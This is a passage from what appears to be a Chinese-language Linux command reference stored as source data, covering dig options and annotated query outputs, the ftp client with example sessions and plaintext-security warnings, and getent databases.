- `+recurse` / `+norecurse`：设置或清除查询中的 RD（recursion desired）位。默认设置，即 dig 发送递归查询；+norecurse 则关闭递归，让服务器只回答自己权威区内的数据或返回 referral。使用 +trace 或 +nssearch 时递归会自动关闭。
- `+multiline` / `+nomultiline`：以易读的多行格式并附带注释来打印记录，对 SOA、DNSKEY 这类字段较多的记录尤其有用。默认每条记录占一行，便于机器解析。
- `+search` / `+nosearch`：使用或不使用 /etc/resolv.conf 中 search 或 domain 指令定义的搜索列表。默认不使用；名称末尾带点时也不会触发搜索。
- `+dnssec` / `+nodnssec`：在查询的 OPT 记录中设置 DO（DNSSEC OK）位，请求服务器一并返回 DNSSEC 相关记录（如 RRSIG、DNSKEY），用于验证域名签名。默认关闭。
- `+subnet=地址[/前缀长度]` / `+nosubnet`：在查询中携带 EDNS Client Subnet 选项，把指定的 IP 或网段告知递归服务器，让其按该客户端位置返回就近结果。+subnet=0 或 +subnet=0.0.0.0/0 表示空地址和零前缀，明确告诉服务器不要使用客户端地址信息。默认不发送。
- `+tcp` / `+notcp`：强制使用或禁用 TCP 查询。默认用 UDP，仅 AXFR、IXFR 等需要可靠传输时自动改用 TCP。
- `+vc` / `+novc`：+tcp 的旧式同义写法，vc 意为虚电路，为向后兼容保留。
- `+time=T`：设置查询超时为 T 秒，默认 5 秒；小于 1 的值按 1 秒计。
- `+tries=T`：设置向服务器发送查询的总尝试次数，默认 3；小于等于 0 时按 1 处理。
- `+retry=T`：设置重试次数，默认 2，不包含首次查询。
- `+ndots=D`：设置名称中至少出现多少个点才被视为绝对名称，默认取 /etc/resolv.conf 的 ndots 值，没有配置时为 1。点数不足的名称会被当作相对名称，在搜索列表中查找。
- `+domain=名称`：把搜索列表设为单一域名称，效果类似 resolv.conf 的 domain 指令，同时启用类似 +search 的处理。
- `+comments` / `+nocomments`：显示或隐藏输出中的注释行（以分号开头的说明），默认显示。
- `+stats` / `+nostats`：显示或隐藏末尾的统计信息（查询时间、响应服务器、时间、消息大小），默认显示。
- `+cmd` / `+nocmd`：显示或隐藏输出开头关于 dig 版本和所用选项的注释，默认显示。
- `+qr` / `+noqr`：打印或不打印实际发出的查询报文，默认不打印，用于核对 dig 究竟发了什么。
- `+question` / `+noquestion`：显示或隐藏 QUESTION SECTION，默认以注释形式显示。
- `+answer` / `+noanswer`：显示或隐藏 ANSWER SECTION，默认显示，是 +noall 之后最常用的开关之一。
- `+authority` / `+noauthority`：显示或隐藏 AUTHORITY SECTION，默认显示。
- `+additional` / `+noadditional`：显示或隐藏 ADDITIONAL SECTION，默认显示。
- `+identify` / `+noidentify`：在 +short 模式下是否显示应答服务器的 IP 和端口，默认不显示。
- `+nssearch` / `+nonssearch`：查找被查询名称所在区的权威服务器，并列出每台服务器对该区的 SOA 记录，默认关闭。
- `+cdflag` / `+nocdflag`：设置或清除 CD（checking disabled）位，请求服务器跳过 DNSSEC 验证。
- `+bufsize=B`：设置通过 EDNS0 宣告的 UDP 缓冲区大小为 B 字节，范围 0 到 65535，非 0 值会发送 EDNS 查询。
- `+edns=#`：指定查询使用的 EDNS 版本，0 到 255，设置后会发送 EDNS 查询。
- `+ttlid` / `+nottlid`：打印记录时显示或不显示 TTL，默认显示。
- `+ttlunits` / `+nottlunits`：用 s、m、h、d、w 这类可读单位显示 TTL，隐含 +ttlid。
- `+cl` / `+nocl`：打印记录时显示或不显示 CLASS，默认不显示。
- `+fail` / `+nofail`：控制收到 SERVFAIL 或 referral 后是否尝试下一台服务器，默认行为由版本决定。
- `+ignore` / `+noignore`：忽略 UDP 应答里的截断标志而不改用 TCP 重试，默认会用 TCP 重试。
- `+onesoa` / `+noonesoa`：执行 AXFR 时只打印起始 SOA 还是同时打印起始和结束两条 SOA，默认两条都打印。
- `+nsid` / `+nonsid`：发送查询时携带 EDNS 名称服务器 ID 请求。
- `+split=W`：把资源记录中较长的十六进制或 base64 字段按 W 字符分段显示，0 表示不分段。''',
    examples: '''**查询 A 记录并逐段读懂完整输出**

下面用一次最典型的 A 记录查询展示 dig 的默认输出。注意其中 IP、TTL、查询耗时、消息 ID 和时间戳会随网络与环境变化，这里给出的是典型形态，重点是看懂每个段落和字段。

```bash
dig www.example.com A
```

输出：

```
; <<>> DiG 9.18.28 <<>> www.example.com A
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 52341
;; flags: qr rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 2, ADDITIONAL: 3

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 1232

;; QUESTION SECTION:
;www.example.com.               IN      A

;; ANSWER SECTION:
www.example.com.        86400   IN      A       93.184.215.14

;; AUTHORITY SECTION:
example.com.            86400   IN      NS      a.iana-servers.net.
example.com.            86400   IN      NS      b.iana-servers.net.

;; ADDITIONAL SECTION:
a.iana-servers.net.     86400   IN      A       199.43.135.53
b.iana-servers.net.     86400   IN      A       199.43.133.53
a.iana-servers.net.     86400   IN      AAAA    2001:500:8f::53

;; Query time: 21 msec
;; SERVER: 192.168.1.1#53(192.168.1.1)
;; WHEN: Sun Nov 22 10:30:15 CST 2026
;; MSG SIZE  rcvd: 178
```

逐段解释如下。开头以分号开头的前两行是注释，`<<>>` 之间是 dig 的版本号和本次参数，`global options: +cmd` 表示启用了显示开头注释的选项。

HEADER 段是应答头部。`opcode: QUERY` 说明这是一次标准查询；`status: NOERROR` 是应答状态码，NOERROR 表示查询成功，常见的其他取值还有 NXDOMAIN（域名不存在）、SERVFAIL（服务器内部错误）、REFUSED（服务器拒绝应答）、FORMERR（格式错误）；`id: 52341` 是查询的事务 ID，用于把应答和请求配对。`flags` 里的 qr 表示这是一条应答报文，rd 表示请求了递归，ra 表示服务器支持递归，如果是权威服务器直接回答还会出现 aa 标志。`QUERY: 1, ANSWER: 1, AUTHORITY: 2, ADDITIONAL: 3` 分别给出问题、答案、授权、附加四个段里的记录条数。

OPT PSEUDOSECTION 是 EDNS 伪记录段，`version: 0` 表示 EDNS0，`udp: 1232` 是服务器愿意接收的 UDP 报文大小；它不属于真正的回答内容，只承载扩展信息。

QUESTION SECTION 复述了发出的提问。`;www.example.com.` 是查询名，末尾的点代表根、表示这是绝对名称；`IN` 是类别；`A` 是查询类型。

ANSWER SECTION 是真正的核心答案。每行依次为名称、TTL、类别、类型、记录数据：`www.example.com.` 是记录名，`86400` 是 TTL（存活时间，单位秒，表示这条结果可被缓存 86400 秒即一天），`IN` 是类别，`A` 是记录类型，`93.184.215.14` 是返回的 IPv4 地址。常见记录类型中，A 把域名指向 IPv4 地址，AAAA 指向 IPv6 地址，CNAME 表示别名并指向另一个域名，MX 给出邮件服务器及其优先级，NS 给出负责该区的权威服务器，TXT 携带任意文本（常用于 SPF、域名验证），SOA 则描述一个区的起始授权信息。

AUTHORITY SECTION 列出该区的权威服务器，这里是两条 NS 记录，说明 example.com 由 a.iana-servers.net 和 b.iana-servers.net 负责。

ADDITIONAL SECTION 是附加信息，通常给出授权服务器的地址，省去客户端再查一次。这里包含两台 NS 的 A 记录和一条 AAAA 记录。

最后是统计行：`Query time` 是查询耗时，`SERVER` 显示应答服务器的地址和端口，`WHEN` 是查询发生的时间，`MSG SIZE rcvd` 是收到的报文字节数。这几行在排障缓存和延迟时很有价值。

**指定公共 DNS 服务器查询**

用 @ 绕过本机缓存，直接向指定服务器发问，常用于确认解析是否已经在全球生效。

```bash
dig @8.8.8.8 example.com A
```

输出（节选 ANSWER 与统计行）：

```
;; ANSWER SECTION:
example.com.            300     IN      A       93.184.215.14

;; Query time: 12 msec
;; SERVER: 8.8.8.8#53(8.8.8.8)
```

这里 SERVER 一行明确显示应答来自 8.8.8.8，而不是本机的默认解析器。

**用 +short 取精简答案**

脚本里通常只要一个 IP，+short 会把所有分段和注释都去掉，只留下答案值。

```bash
dig +short example.com A
```

输出：

```
93.184.215.14
```

如果域名有多条 A 记录，会每行一个依次列出。

**用 +noall +answer 精确控制输出**

想保留答案段的完整字段（含 TTL 和类型）但不要其他内容时，先关掉所有显示再打开答案段。

```bash
dig +noall +answer example.com MX
```

输出：

```
example.com.            3600    IN      MX      10 mail.example.com.
example.com.            3600    IN      MX      20 mail2.example.com.
```

MX 记录的数字是优先级，数值越小越优先。

**查询 MX 邮件交换记录**

排查邮件收发问题时查看域名的邮件服务器配置。

```bash
dig example.com MX +short
```

输出：

```
10 mail.example.com.
20 mail2.example.com.
```

**查询 AAAA 记录**

确认域名是否配置了 IPv6 地址。

```bash
dig AAAA example.com +short
```

输出（若已配置 IPv6）：

```
2606:2800:21f:cb07:6820:80da:af6b:8b2c
```

**查询 NS 记录**

查看某个域由哪些权威服务器负责。

```bash
dig example.com NS +short
```

输出：

```
a.iana-servers.net.
b.iana-servers.net.
```

**查询 TXT 记录**

TXT 常用于 SPF 反垃圾邮件策略和域名所有权验证。

```bash
dig example.com TXT +short
```

输出：

```
"v=spf1 -all"
```

**查询 CNAME 别名**

确认一个名称是否指向另一个规范名称。

```bash
dig www.example.com CNAME +short
```

输出：

```
example.com.
```

**查询 SOA 并以多行显示**

SOA 字段较多，配合 +multiline 会加上注释，读起来更清楚。

```bash
dig example.com SOA +multiline +noall +answer
```

输出：

```
example.com.            86400 IN SOA a.iana-servers.net. hostmaster.iana.org. (
                                2024010101 ; serial
                                10800      ; refresh (3 hours)
                                3600       ; retry (1 hour)
                                604800     ; expire (1 week)
                                86400      ; minimum (1 day)
                                )
```

其中 serial 是区数据的序列号，每次修改区文件都应递增；refresh、retry、expire、minimum 分别是从服务器刷新、重试、过期和否定缓存的时间。

**反向查询 IP 对应的域名**

用 -x 把地址反解为主机名，无需手工拼 in-addr.arpa。

```bash
dig -x 8.8.8.8 +short
```

输出：

```
dns.google.
```

等价的手写形式是 dig 8.8.8.8.in-addr.arpa PTR。

**追踪完整解析链路**

+trace 从根服务器开始逐级追踪委派，用来定位解析在哪一层出错。

```bash
dig +trace example.com A
```

输出会依次列出根服务器、顶级域服务器、权威服务器的应答，每段都带有收到来自哪台服务器的注释，最终在权威服务器段给出答案。若某一级返回 SERVFAIL 或迟迟没有 referral，问题通常就出在那里。

**对比递归与非递归查询**

+norecurse 关闭递归，可观察服务器是给出权威答案还是只返回 referral。

```bash
dig +norecurse example.com A
```

输出（节选 HEADER 与 AUTHORITY）：

```
;; flags: qr; QUERY: 1, ANSWER: 0, AUTHORITY: 2, ADDITIONAL: 0

;; AUTHORITY SECTION:
example.com.            86400   IN      NS      a.iana-servers.net.
example.com.            86400   IN      NS      b.iana-servers.net.
```

注意 flags 里不再有 ra/rd 的组合含义所暗示的完整答案，ANSWER 为 0，服务器只给出 NS 参考信息。

**查询 DNSSEC 签名记录**

+dnssec 请求服务器一并返回签名，用于验证应答的真实性。

```bash
dig example.com A +dnssec +noall +answer
```

输出：

```
example.com.            300     IN      A       93.184.215.14
example.com.            300     IN      RRSIG   A 8 2 300 20261201000000 20261101000000 12345 example.com. ...
```

RRSIG 记录保存了对 A 记录的数字签名，配合 DNSKEY 可以完成验证链。

**携带 EDNS 客户端子网信息**

+subnet 把客户端所在网段告知递归服务器，便于返回就近节点。

```bash
dig @8.8.8.8 example.com +subnet=203.0.113.0/24 +short
```

输出：

```
93.184.215.14
```

应答中的 OPT 段会回显所收到的子网信息，可用 dig @8.8.8.8 example.com +subnet=203.0.113.0/24 查看完整输出确认。

**批处理模式一次查多个域名**

把多条查询写进文件，每行一条，用 -f 一次读完，适合批量核对。

```bash
cat queries.txt
dig -f queries.txt +short
```

queries.txt 内容：

```
example.com A
example.org MX
example.net NS
```

输出：

```
93.184.215.14
10 mail.example.org.
a.iana-servers.net.
b.iana-servers.net.
```

**向非标准端口查询**

测试监听在其他端口上的名称服务器时用 -p 指定端口。

```bash
dig @127.0.0.1 -p 5353 example.com +short
```

输出为测试服务器返回的答案；若端口上没有服务，通常会得到超时或 REFUSED。

**强制使用 IPv4 或 IPv6 传输**

在多栈网络里可以限制查询只走某一种协议，便于验证连通性。

```bash
dig -4 example.com +short
dig -6 @2001:4860:4860::8888 example.com +short
```

输出均为对应域名解析出的地址；第一条走 IPv4 传输，第二条经 IPv6 地址向服务器查询。''',
  ),
  LinuxCommand(
    name: 'ftp',
    category: CategoryId.network,
    function: '通过 FTP 协议与远程服务器交互式传输文件',
    basicUsage: '''```bash
ftp [选项] [user@host [端口]]
```

ftp 是 FTP 协议的命令行客户端，用来连接远程 FTP 服务器、浏览目录、上传和下载文件。启动后如果不带主机参数，会进入 `ftp>` 交互提示符，等待你逐条输入命令；如果命令行带了主机名，则会立即尝试连接该主机，连上后再进入交互界面。交互命令大致分为连接管理（open、user、pass、close、bye）、目录浏览（ls、cd、pwd、lcd）、文件传输（get、put、mget、mput）和传输设置（binary、ascii、prompt、passive）几类，命令名可以简写到最短的唯一前缀。

连接时最常用的流程是：先 open 主机建立控制连接，再按提示输入用户名和密码，成功后用 ls 看目录、cd 切换远程目录、get 下载、put 上传，最后 bye 结束会话。也可以把用户名写成 user@host 的形式由命令行直接给出，此时通常只提示输入密码。FTP 使用两条连接：一条是控制连接，默认在 21 端口，用来传命令和响应；另一条是数据连接，用来真正传文件内容。主动模式下由服务器回连客户端的某个端口，被动模式下由客户端连服务器给出的端口，因此客户端位于防火墙或 NAT 之后时通常要用被动模式，否则数据连接建立不起来。

必须严肃提醒：传统 FTP 以明文传输一切，包括用户名、密码和文件内容，任何能抓到网络流量的人都能看到这些敏感信息。它也不验证服务器身份，容易遭遇中间人攻击。因此 FTP 只适合在可信的封闭网络中使用，或者传输公开的、不敏感的资料；涉及账号密码和私密数据的传输应改用基于 SSH 的 sftp 或 scp。这个安全缺陷是 FTP 协议本身的，任何客户端选项都无法弥补。

关于模式选择，-p 启用被动模式，-A 启用主动模式。在 GNU inetutils 的实现里主动模式是 ftp 的默认模式，而以 pftp 名字启动时默认进入被动模式；有些其他实现则把被动模式作为默认。由于被动模式对客户端防火墙更友好，实践中经常显式用 -p。命令行选项大多有对应的交互命令，例如 -i 对应 prompt off、-g 对应 glob、-n 对应不让自动登录，理解这种对应关系有助于在两个层面灵活使用。

自动化场景下可以把一串命令通过管道或 here-doc 喂给 ftp，配合 -i 关闭逐个确认、-n 配合 .netrc 提供凭据，就能实现免交互的批量传输。不过由于明文协议的安全性问题，新的自动化任务更推荐直接用 sftp 的批处理模式。''',
    options: '''- `-i, --no-prompt`：关闭多文件传输时的交互式提示。使用 mget、mput 批量传文件时不加它会对每个文件询问是否传输，加上后一次性全部传完，适合脚本。对应交互命令 prompt off。

- `-n, --no-login`：禁止初始连接时自动登录。默认情况下 ftp 会读取用户家目录下的 .netrc 文件尝试自动登录；加 -n 后不会这样做，改为由你手动输入用户名密码，或先用 user 命令登录。注意 .netrc 通常用明文保存密码，本身也有安全风险。

- `-v, --verbose`：详细模式，显示远端服务器的全部响应信息以及数据传输统计。交互模式下这通常是默认行为，批处理或脚本中显式加上可以看清每一步的协议应答。

- `-d, --debug`：启用调试输出，显示客户端和服务器之间交换的命令与响应，便于排查连接或传输异常。调试输出可能包含敏感信息，不要在公共环境随意留存。

- `-g, --no-glob`：禁用文件名通配符展开。默认 ftp 会把本地或远程命令中的 *、? 等通配符展开，关闭后它们被当作普通字符处理，适合文件名里真的含有这些符号的情况。对应交互命令 glob。

- `-p, --passive`：启用被动模式传输。被动模式下由客户端发起数据连接，适合客户端位于防火墙或 NAT 之后的环境；要求服务器支持 PASV。GNU inetutils 中主动模式是 ftp 的默认，因此这条选项常被显式使用。

- `-A, --active`：启用主动模式传输。主动模式下服务器主动回连客户端指定端口，当服务器不支持被动模式或网络允许回连时可用；客户端有防火墙或 NAT 时往往失败。

- `-e, --no-edit`：禁用命令行编辑和历史功能。批处理模式、没有终端或 TERM 未设置或为 dumb 时这已经是默认行为；显式加上可以确保脚本中不受 readline 之类功能干扰。

- `-t, --trace`：启用包跟踪，打印数据包的流动情况。GNU 手册注明该功能尚未实现，所以在很多版本里加上它并不会产生可见变化；不要指望它替代 -d 的调试输出。

- `--prompt[=提示文字]`：即使标准输入不是终端也打印命令提示符，可选地用给定文字替代默认的 ftp>。用于在记录会话或批处理时让输出更易读，例如 --prompt=MYFTP 会把提示符改成 MYFTP>。注意这个选项的参数是可选的，写作 --prompt 时使用默认提示符。

- `-4, --ipv4`：初始只使用 IPv4 地址解析和连接，用于主机同时有两类地址时明确选择 IPv4。

- `-6, --ipv6`：初始只使用 IPv6 地址解析和连接，仅在双方都支持 IPv6 时可用。

- `-N netrc, --netrc=netrc`：指定一个替代的 .netrc 文件位置，覆盖 NETRC 环境变量和默认的 \$HOME/.netrc。当不同服务器用不同凭据文件时有用，注意该文件通常以明文保存密码，权限应设为 600。

- `--usage`：显示简短的用法说明并退出。

- `-?, --help`：显示帮助列表并退出，列出所有可用选项。

- `-V, --version`：显示程序版本并退出，用于确认当前实现是 GNU inetutils 还是其他版本，因为不同实现的选项和默认行为有差异。''',
    examples: '''**连接服务器并完成一次登录**

命令行给出主机后会自动连接，随后按提示输入用户名和密码，成功后出现 ftp> 提示符。

```bash
ftp 192.168.1.10
```

输出：

```
Connected to 192.168.1.10.
220 (vsFTPd 3.0.3)
Name (192.168.1.10:alice): alice
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
```

逐行含义：`Connected to ...` 表示控制连接的 TCP 已建立；`220 (vsFTPd 3.0.3)` 是服务器欢迎横幅，220 表示服务就绪，括号里常带服务器软件版本；`Name (...)` 是用户名提示，括号内是当前本地用户名作为默认值；`331 Please specify the password.` 表示用户名被接受、还需要密码；`Password:` 输入时字符不回显；`230 Login successful.` 表示登录成功；后面两行是服务器类型和默认传输模式的说明；最后的 `ftp>` 是交互提示符。注意横幅泄露了服务器版本，运维上应考虑隐藏版本号以减少信息暴露，而作为使用者不要在这一步输入任何敏感于该服务器之外的内容，因为整个会话是明文的。

**禁止自动登录后手动指定用户**

用 -n 阻止读取 .netrc 自动登录，进入会话后用 user 命令提供凭据，适合临时用不同账号连接。

```bash
ftp -n 192.168.1.10
```

输出：

```
ftp> user bob
331 Please specify the password.
Password:
230 Login successful.
ftp>
```

`user` 命令把用户名发给服务器，随后收到 331 提示并输入密码，230 表示成功。也可以写成 `user bob secretpassword`，但密码会出现在命令行历史中且以明文发送，极不安全，不推荐。

**以匿名方式登录公开服务器**

用户名 anonymous、密码通常是邮箱地址，多数公开 FTP 服务器允许这种登录以下载公开资料。

```bash
ftp ftp.example.org
```

输出：

```
Name (ftp.example.org:alice): anonymous
331 Anonymous login ok, send your complete email address as your password.
Password:
230 Anonymous access granted.
ftp>
```

匿名登录只应用于获取公开资源。由于全程明文，输入真实邮箱地址也会被人看到，建议用一个专用的一次性地址。

**浏览远程目录并切换路径**

ls 列出远程目录，cd 切换远程目录，pwd 显示远程当前目录。

```bash
ftp> pwd
257 "/home/alice" is the current directory
ftp> ls
227 Entering Passive Mode (192,168,1,10,195,80).
150 Opening ASCII mode data connection for file list
-rw-r--r--   1 alice  alice    1420 Nov 22 10:30 report.pdf
drwxr-xr-x   2 alice  alice    4096 Nov 22 09:12 data
226 Transfer complete.
ftp> cd data
250 Directory successfully changed.
```

`257` 响应给出当前远程目录；`227 Entering Passive Mode` 后的括号里是服务器 IP 和端口的两个数字，端口等于第一个数乘 256 加第二个数，这里即 195×256+80=50000；`150` 表示数据连接即将打开；接着是文件列表；`226 Transfer complete.` 表示数据传输结束。`250` 表示目录切换成功。这些三位数字是 FTP 的标准应答码，读日志时很有帮助。

**下载单个文件**

用 get 下载，第二个参数可指定本地保存的名字。

```bash
ftp> get report.pdf
227 Entering Passive Mode (192,168,1,10,195,81).
150 Opening BINARY mode data connection for report.pdf (1420 bytes).
226 Transfer complete.
1420 bytes received in 0.0012 secs (1.2 Mbytes/s)
```

`150` 行的括号里是文件大小 1420 字节，`226` 表示传完，最后一行是实际收到的字节数、耗时和折算速率。省略本地文件名时以远程原名保存到本地当前目录，想改名就写 `get report.pdf report-old.pdf`。远程路径含空格时需要引号。

**上传单个文件**

用 put 上传，第一个参数是本地文件，第二个是远程目标名。

```bash
ftp> put notes.txt
227 Entering Passive Mode (192,168,1,10,195,82).
150 Opening BINARY mode data connection for notes.txt
226 Transfer complete.
820 bytes sent in 0.0009 secs (0.9 Mbytes/s)
```

最后一行显示已发送字节数、耗时和速率。上传前要确认远程当前目录可写；若服务器拒绝，会看到 550 Permission denied 之类的响应。

**切换到二进制模式传输程序或压缩包**

FTP 的 ascii 模式会对换行符做转换，传图片、压缩包、可执行文件时必须用 binary 模式。

```bash
ftp> binary
200 Type set to I.
ftp> get image.zip
150 Opening BINARY mode data connection for image.zip (204800 bytes).
226 Transfer complete.
204800 bytes received in 0.12 secs (1.7 Mbytes/s)
```

`Type set to I.` 中的 I 指 Image，即二进制类型；对应的 `ascii` 命令会返回 `Type set to A.`。很多现代客户端会在登录时根据双方系统自动协商模式并显示 Using binary mode to transfer files，但手工确认仍是好习惯，尤其在和非 Unix 系统互传时。

**批量下载并关闭逐个询问**

mget 支持通配符批量下载，默认每个文件都会询问，用 -i 或交互命令 prompt off 关闭。

```bash
ftp -i 192.168.1.10
```

输出：

```
ftp> mget *.log
227 Entering Passive Mode (192,168,1,10,195,83).
150 Opening BINARY mode data connection for access.log (10240 bytes).
226 Transfer complete.
10240 bytes received in 0.01 secs (1.0 Mbytes/s)
227 Entering Passive Mode (192,168,1,10,195,84).
150 Opening BINARY mode data connection for error.log (3812 bytes).
226 Transfer complete.
3812 bytes received in 0.004 secs (0.9 Mbytes/s)
```

没有 -i 时每个文件前会出现 `mget access.log?` 这样的确认提示，输入 y 才传。通配符由服务器解释，不同服务器对模式的支持略有差异；若不想让本地展开通配符，可配合 -g。

**批量上传多个文件**

mput 与 mget 对称，把多个本地文件送到远程目录。

```bash
ftp> prompt off
ftp> mput *.txt
227 Entering Passive Mode (192,168,1,10,195,85).
150 Opening BINARY mode data connection for notes.txt
226 Transfer complete.
820 bytes sent in 0.0009 secs (0.9 Mbytes/s)
```

prompt off 关闭逐个确认；需要恢复时用 prompt on。上传大量小文件时每个文件都要重新建立一条数据连接，总耗时会明显长于单个大文件。

**显式使用被动模式绕过客户端防火墙**

用 -p 或在会话里输入 passive，让客户端发起数据连接，适合自己在 NAT 或防火墙后面的情况。

```bash
ftp -p 192.168.1.10
```

输出（下载时）：

```
ftp> get report.pdf
227 Entering Passive Mode (192,168,1,10,195,86).
150 Opening BINARY mode data connection for report.pdf (1420 bytes).
226 Transfer complete.
```

`227` 响应就是被动模式的标志，服务器把用于数据连接的 IP 和端口告诉客户端，由客户端去连。若换成主动模式，会看到 `200 PORT command successful` 和 `150 Opening ...`，表示服务器按客户端给出的端口回连；客户端有 NAT 时这个回连经常失败，表现为目录列表或传输卡住后超时。

**切换到主动模式**

用 -A 或交互命令 active 强制主动模式，仅在服务器不支持被动模式时使用。

```bash
ftp -A 192.168.1.10
```

输出（下载时）：

```
ftp> get report.pdf
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for report.pdf (1420 bytes).
226 Transfer complete.
```

`200 PORT command successful` 表明主动模式下客户端已把监听端口告诉服务器，服务器将回连；后面的提示甚至建议你改用 PASV。客户端有防火墙时，回连很可能被拦截并导致传输超时。

**关闭通配符展开以处理特殊文件名**

用 -g 让星号、问号按字面处理，而不是被展开成通配符。

```bash
ftp -g 192.168.1.10
```

输出：

```
ftp> get report*.pdf
227 Entering Passive Mode (192,168,1,10,195,87).
550 Failed to open file.
```

关闭 globbing 后 `report*.pdf` 被当成真实文件名发给服务器，若服务器上没有这个名字就会报 550。这个选项主要用于文件名里真的含有星号或问号的情况，普通下载不要开启。交互模式下用 glob 命令切换。

**用详细模式观察服务器应答**

-v 让服务器响应和传输统计完整显示，便于确认每一步是否成功。

```bash
ftp -v 192.168.1.10
```

输出（节选）：

```
220 (vsFTPd 3.0.3)
331 Please specify the password.
230 Login successful.
```

每个三位应答码的含义可查 FTP 规范：2 开头表示成功，3 开头表示需要进一步输入，4 开头表示临时失败，5 开头表示永久失败。看到 5xx 就该检查路径、权限或命令拼写，看到 4xx 可以稍后重试。

**用调试模式排查连接异常**

-d 打印客户端与服务器之间交换的命令和响应，定位卡在哪一步。

```bash
ftp -d 192.168.1.10
```

输出（节选）：

```
---> USER alice
331 Please specify the password.
---> PASS XXXX
230 Login successful.
```

`--->` 开头的是客户端发出的命令，`PASS XXXX` 后面的密码以占位形式出现而非明文显示，这是客户端的保护措施，但网络上传输的仍是明文。调试输出可能包含路径等敏感信息，不要随意保存到公共位置。

**关闭命令行编辑以便脚本稳定运行**

-e 禁用命令行编辑和历史，适合没有终端、TERM 未设置或批处理的环境。

```bash
ftp -e -i 192.168.1.10
```

进入会话后不能再用方向键调历史或做行编辑，输入即提交；这在管道驱动的脚本中反而更可预测，避免 readline 干扰喂入的命令流。

**自定义交互提示符**

--prompt 让非终端环境下也显示提示符，还可以指定自定义文字。

```bash
ftp --prompt=MYFTP 192.168.1.10
```

输出：

```
220 (vsFTPd 3.0.3)
Name (192.168.1.10:alice): alice
331 Please specify the password.
Password:
230 Login successful.
MYFTP>
```

提示符从默认的 ftp> 变成 MYFTP>，便于在录制的会话日志里区分不同的 ftp 实例。写作 --prompt 而不带参数时使用默认提示符 ftp>，注意参数可选这一点和 --prompt=文字 的写法要分清。

**强制使用 IPv4 或 IPv6**

主机同时有两类地址时用 -4 或 -6 明确选择协议族。

```bash
ftp -4 ftp.example.org
ftp -6 ftp.example.org
```

若 IPv6 路径不通且没有自动回退，显式 -4 往往能连上；只有 IPv6 的环境则需要 -6。

**用管道批量执行并自动退出**

把命令序列通过 here-doc 交给 ftp，配合 -i 免确认、末尾 bye 退出，就能实现自动化。

```bash
ftp -i 192.168.1.10 <<\u0027EOF\u0027
user alice secretpassword
binary
cd /var/log
mget *.log
bye
EOF
```

最后一行 221 Goodbye. 是对 bye 的正常响应。不过这里的用户名和密码出现在脚本里并以明文传输，任何能看到脚本或抓到流量的人都能拿到凭据；自动化任务应优先改用基于 SSH 的 sftp 批处理，并只把 ftp 用在可信网络内的公开资源上。''',
  ),
  LinuxCommand(
    name: 'getent',
    category: CategoryId.network,
    function: '从名称服务切换库读取系统数据库中的条目',
    basicUsage: '''```bash
getent [选项...] 数据库 [键...]
```

getent 用来查询系统数据库里的记录，它的特别之处在于并不固定去读某一个本地文件，而是按照 /etc/nsswitch.conf 中配置的来源顺序，通过名称服务切换（NSS）机制逐个查找。也就是说，同样查一个用户，结果可能来自本地的 /etc/passwd，也可能来自 LDAP 或 NIS；查一个主机名，结果可能来自 /etc/hosts，也可能由 DNS 返回。它把各种来源统一成一个入口，所以脚本里不必关心信息究竟存放在哪里，只要按数据库名和键去问即可。

用法是给出一个数据库名和一或多个键。给了键就只返回匹配的记录，不给键就列出该数据库支持的全部记录，但并非所有数据库都支持枚举，比如 ethers 就必须给键。常见的数据库包括 passwd（用户）、group（组）、hosts（主机名与地址）、services（服务与端口）、protocols（协议）、networks（网络名）等，此外还有 ahosts、ahostsv4、ahostsv6、shadow、gshadow、aliases、ethers、netgroup、initgroups、rpc 等。

理解它和直接查看 /etc/hosts 或直接用 DNS 查询工具的区别很重要：直接读 /etc/hosts 只能看到本地静态配置的那几行，看不到 DNS 里的域名；直接做 DNS 查询则只会得到 DNS 的答案，不会包含本机 hosts 文件里手工写的映射。getent 按 nsswitch 配置的顺序把两类来源都纳入，因此看到的结果更接近系统实际解析时使用的结果，这正是排查"为什么这个域名在本机能通、别的机器不通"这类问题时的价值所在。需要批量查询时，只要一次给出多个键，它会依次输出每条匹配记录，省去反复调用。''',
    options: '''- `hosts`：主机数据库。给主机名就返回其地址，给 IPv4 或 IPv6 地址就做反向查询返回主机名；不给键则枚举主机表。结果取决于 /etc/nsswitch.conf 中 hosts 一行的配置顺序。
- `ahosts`：与 hosts 类似，但内部调用 getaddrinfo，给键时返回所有套接字地址结构，结果中会把 IPv4 和 IPv6 地址都列出来。ahostsv4 与 ahostsv6 分别只取 IPv4 和 IPv6 地址。
- `passwd`：用户账号数据库。给用户名或 UID 返回对应的一条记录，不给键则列出全部用户；来源可以是 /etc/passwd，也可以是 NSS 配置中的其他后端。
- `group`：用户组数据库。给组名或 GID 返回对应记录，不给键则列出全部组。
- `services`：网络服务数据库，记录服务名与端口号、协议的对应关系。给服务名或端口号查询，不给键则列出全部服务。
- `protocols`：网络协议数据库，记录协议名与协议编号。给协议名或编号查询，不给键则列出全部协议。
- `networks`：网络名数据库，记录网络名与网络地址的对应关系。给网络名或地址查询，不给键则列出全部网络。
- `shadow`：影子口令数据库，给用户名查询对应记录，不给键则枚举；通常需要相应权限才能读取。
- `gshadow`：组影子口令数据库，给组名查询对应记录。
- `aliases`：邮件别名数据库，给别名查询对应的邮件目标。
- `ethers`：以太网地址数据库，给主机名或 MAC 地址查询另一端的地址。该数据库不支持枚举，必须提供键。
- `netgroup`：网络组数据库，给一个网络组名查询其中的主机、用户和域三元组；也可以给三个键做匹配。不支持枚举。
- `initgroups`：给定用户名，列出其所属的所有组。不支持枚举，必须提供键。
- `rpc`：RPC 程序号数据库，给程序名或编号查询对应记录。
- `-s 服务` / `--service 服务`：用指定的 NSS 服务覆盖所有数据库。例如 getent -s files passwd 强制只从本地文件查用户，绕过 LDAP 等网络来源，用于确认本地文件里究竟有什么。
- `-s 数据库:服务` / `--service 数据库:服务`：只对指定数据库用指定服务覆盖，其余数据库照旧。该选项可以重复多次，但同一数据库以最后一次为准。
- `-i` / `--no-idn`：在 ahosts 及 getaddrinfo 的查询中禁用国际化域名编码，避免自动把非 ASCII 域名转成 punycode。处理不支持 IDN 的环境时可能用到。
- `-?` / `--help`：打印用法摘要后退出。
- `--usage`：打印简短的用法说明后退出。
